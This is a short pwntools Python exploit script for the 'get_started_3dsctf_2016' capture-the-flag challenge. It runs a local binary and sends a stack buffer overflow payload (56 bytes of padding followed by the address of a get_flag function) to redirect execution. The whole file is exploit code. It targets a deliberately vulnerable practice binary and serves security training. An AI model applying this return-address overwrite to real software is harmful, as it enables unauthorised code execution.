from pwn import *
context(os = 'linux', arch = 'i386', log_level = 'debug')

q = process(r'E:\ctf\CTF2\PWN\get_started_3dsctf_2016\f5b5ad3d70129752edfdf90468f664ff0dc93f06c1e7c7ac1666ad2768ef1232')

# get_flag	.text	080489A0	0000007A	0000000C	00000008	R	.	.	.	.	.	.	T	.	.
payload = flat(b'a' * 56, p32(0x80489A0))
q.sendline(payload)
q.interactive()